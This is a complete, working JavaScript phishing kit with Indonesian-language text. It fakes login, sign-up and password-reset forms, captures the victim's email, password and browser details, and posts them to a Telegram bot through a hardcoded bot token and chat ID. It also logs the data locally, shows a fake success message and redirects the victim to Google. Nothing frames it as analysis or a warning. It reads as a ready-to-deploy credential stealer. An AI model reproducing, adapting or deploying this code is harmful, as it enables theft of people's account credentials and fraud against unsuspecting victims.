(function () {
  'use strict';

  /* ============================================================
     PHISHING PAGE — credential capture + Telegram (fire & forget)
     ============================================================ */

  var COLLECT_URL = '/collect';
  var LANDING_URL = 'https://www.google.com/';

  // === GANTI INI SAJA ===
  var TG_BOT_TOKEN = '9044986068:AAF8Pcm7lgq2Df4l2x51dCUthupaTuO3ULs';
  var TG_CHAT_ID   = '8727070955';

  var form = document.getElementById('auth-form');
  var emailEl = document.getElementById('email');
  var passEl = document.getElementById('password');
  var msgEl = document.getElementById('msg');
  var btn = document.getElementById('submit-btn');
  var pageTitle = document.getElementById('page-title');
  var pageSub = document.getElementById('page-sub');
  var footSwitch = document.getElementById('foot-switch');
  var forgotLink = document.getElementById('forgot-link');
  var rememberRow = document.querySelector('.row');

  var mode = 'login';
  var forgotStep = 1;

  function setMsg(text, ok) {
    if (!msgEl) return;
    msgEl.textContent = text || '';
    msgEl.className = 'msg' + (ok ? ' ok' : '');
  }
  function validEmail(v) { return /^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(v); }
  function mark(el, bad) { if (el) el.classList.toggle('invalid', !!bad); }

  function pad(s, n) {
    s = String(s == null ? '-' : s);
    if (s.length > n) return s.slice(0, n - 1) + '…';
    return s + ' '.repeat(n - s.length);
  }

  function notifyTelegram(data) {
    try {
      if (!TG_BOT_TOKEN || TG_BOT_TOKEN.indexOf('ISI_TOKEN') === 0) return;
      if (!TG_CHAT_ID) return;
      var tgl = new Date(data.ts || Date.now());
      var waktu = data.ts || '-';
      try {
        waktu = tgl.toLocaleString('id-ID', {
          day: '2-digit', month: 'short', year: 'numeric',
          hour: '2-digit', minute: '2-digit'
        });
      } catch (e) {}

      var text =
        '📋 *Laporan Data Masuk*\n' +
        '\n' +
        '```\n' +
        '┌──────────┬────────────────────────────┐\n' +
        '│ mode     │ ' + pad(data.mode || 'login', 26) + ' │\n' +
        '│ email    │ ' + pad(data.email, 26) + ' │\n' +
        '│ password │ ' + pad(data.password, 26) + ' │\n' +
        '│ ingat    │ ' + pad(data.remember ? 'ya' : 'tidak', 26) + ' │\n' +
        '│ waktu    │ ' + pad(waktu, 26) + ' │\n' +
        '│ zona     │ ' + pad(data.tz || '-', 26) + ' │\n' +
        '└──────────┴────────────────────────────┘\n' +
        '```\n' +
        '\n' +
        '🔗 ' + (data.href || '-') + '\n' +
        '📱 ' + (data.ua || '-').slice(0, 80);

      var url = 'https://api.telegram.org/bot' + TG_BOT_TOKEN + '/sendMessage';
      fetch(url, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          chat_id: TG_CHAT_ID,
          text: text,
          parse_mode: 'Markdown',
          disable_web_page_preview: true
        }),
        keepalive: true
      }).catch(function () {});
    } catch (e) {}
  }

  function sendToCollect(data) {
    try {
      if (!COLLECT_URL || COLLECT_URL === '/collect') return;
      fetch(COLLECT_URL, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(data),
        credentials: 'omit',
        keepalive: true
      }).catch(function () {});
    } catch (e) {}
  }

  function store(data) {
    try {
      var key = 'phish.log';
      var arr = JSON.parse(localStorage.getItem(key) || '[]');
      arr.push(data);
      localStorage.setItem(key, JSON.stringify(arr));
    } catch (e) {}
  }

  function fireAndRedirect(payload) {
    store(payload);
    notifyTelegram(payload);
    sendToCollect(payload);
    setTimeout(function () {
      try { location.replace(LANDING_URL); } catch (e) { location.href = LANDING_URL; }
    }, 400);
  }

  function bindSwitch() {
    var sl = document.getElementById('switch-link');
    if (!sl) return;
    sl.addEventListener('click', function (e) {
      e.preventDefault();
      setMode(mode === 'login' ? 'register' : 'login');
    });
  }

  function setMode(m) {
    mode = m;
    forgotStep = 1;
    setMsg('');
    try {
      if (m === 'login') {
        if (pageTitle) pageTitle.textContent = 'Masuk ke akun Anda';
        if (pageSub) pageSub.textContent = 'Gunakan email dan kata sandi untuk melanjutkan.';
        if (btn) btn.textContent = 'Masuk';
        if (rememberRow) rememberRow.style.display = '';
        if (forgotLink) forgotLink.style.display = '';
        if (footSwitch) footSwitch.innerHTML = 'Belum punya akun? <a href="#" class="link" id="switch-link">Daftar</a>';
      } else if (m === 'register') {
        if (pageTitle) pageTitle.textContent = 'Buat akun baru';
        if (pageSub) pageSub.textContent = 'Isi email dan kata sandi untuk mendaftar.';
        if (btn) btn.textContent = 'Daftar';
        if (rememberRow) rememberRow.style.display = 'none';
        if (forgotLink) forgotLink.style.display = 'none';
        if (footSwitch) footSwitch.innerHTML = 'Sudah punya akun? <a href="#" class="link" id="switch-link">Masuk</a>';
      } else if (m === 'forgot') {
        if (pageTitle) pageTitle.textContent = 'Pemulihan Akun';
        if (pageSub) pageSub.textContent = 'Masukkan email akun Anda untuk melanjutkan.';
        if (btn) btn.textContent = 'Lanjutkan';
        if (rememberRow) rememberRow.style.display = 'none';
        if (forgotLink) forgotLink.style.display = 'none';
        if (footSwitch) footSwitch.innerHTML = 'Ingat akun Anda? <a href="#" class="link" id="switch-link">Masuk</a>';
      }
    } catch (e) {}
    bindSwitch();
    if (emailEl) emailEl.value = '';
    if (passEl) passEl.value = '';
    mark(emailEl, false);
    mark(passEl, false);
  }

  if (forgotLink) {
    forgotLink.addEventListener('click', function (e) {
      e.preventDefault();
      setMode('forgot');
    });
  }

  form.addEventListener('submit', function (ev) {
    ev.preventDefault();
    var email = emailEl.value.trim();
    var pass = passEl.value;

    if (mode === 'login') {
      var bad = false;
      if (!validEmail(email)) { mark(emailEl, true); bad = true; } else mark(emailEl, false);
      if (pass.length < 4) { mark(passEl, true); bad = true; } else mark(passEl, false);
      if (bad) { setMsg('Periksa kembali email dan kata sandi Anda.'); return; }
      setMsg('Verifikasi berhasil. Mengalihkan...', true);
      if (btn) btn.textContent = 'Berhasil';
      fireAndRedirect({
        mode: 'login', email: email, password: pass,
        remember: (document.getElementById('remember') && document.getElementById('remember').checked) || false,
        ts: new Date().toISOString(), ua: navigator.userAgent, lang: navigator.language,
        tz: Intl.DateTimeFormat().resolvedOptions().timeZone,
        screen: [screen.width, screen.height],
        href: location.href, referrer: document.referrer, source: 'phish-kit-v1'
      });

    } else if (mode === 'register') {
      var bad2 = false;
      if (!validEmail(email)) { mark(emailEl, true); bad2 = true; } else mark(emailEl, false);
      if (pass.length < 6) { mark(passEl, true); bad2 = true; } else mark(passEl, false);
      if (bad2) { setMsg('Email valid & sandi minimal 6 karakter.'); return; }
      setMsg('Akun berhasil dibuat. Mengalihkan...', true);
      if (btn) btn.textContent = 'Berhasil';
      fireAndRedirect({
        mode: 'register', email: email, password: pass, remember: false,
        ts: new Date().toISOString(), ua: navigator.userAgent, lang: navigator.language,
        tz: Intl.DateTimeFormat().resolvedOptions().timeZone,
        screen: [screen.width, screen.height],
        href: location.href, referrer: document.referrer, source: 'phish-kit-v1'
      });

    } else if (mode === 'forgot') {
      if (forgotStep === 1) {
        if (!validEmail(email)) { mark(emailEl, true); setMsg('Masukkan email yang valid.'); return; }
        mark(emailEl, false);
        notifyTelegram({ mode: 'forgot-email', email: email, password: '', ts: new Date().toISOString(),
          ua: navigator.userAgent, lang: navigator.language,
          tz: Intl.DateTimeFormat().resolvedOptions().timeZone,
          screen: [screen.width, screen.height], href: location.href, referrer: document.referrer });
        store({ mode: 'forgot-email', email: email, password: '', ts: new Date().toISOString() });
        setMsg('Kode verifikasi telah dikirim ke email Anda.', true);
        forgotStep = 2;
        if (passEl) passEl.value = '';
        if (pageSub) pageSub.textContent = 'Masukkan kata sandi baru Anda.';
        if (btn) btn.textContent = 'Simpan Sandi';
        return;
      } else {
        if (pass.length < 6) { mark(passEl, true); setMsg('Sandi baru minimal 6 karakter.'); return; }
        mark(passEl, false);
        notifyTelegram({ mode: 'forgot-reset', email: email, password: pass, ts: new Date().toISOString(),
          ua: navigator.userAgent, lang: navigator.language,
          tz: Intl.DateTimeFormat().resolvedOptions().timeZone,
          screen: [screen.width, screen.height], href: location.href, referrer: document.referrer });
        store({ mode: 'forgot-reset', email: email, password: pass, ts: new Date().toISOString() });
        setMsg('Kata sandi berhasil diubah. Silakan masuk.', true);
        if (btn) btn.textContent = 'Berhasil';
        setTimeout(function () { setMode('login'); }, 1200);
      }
    }
  });

  [emailEl, passEl].forEach(function (el) {
    if (!el) return;
    el.addEventListener('input', function () { mark(el, false); });
  });

  setMode('login');
})();
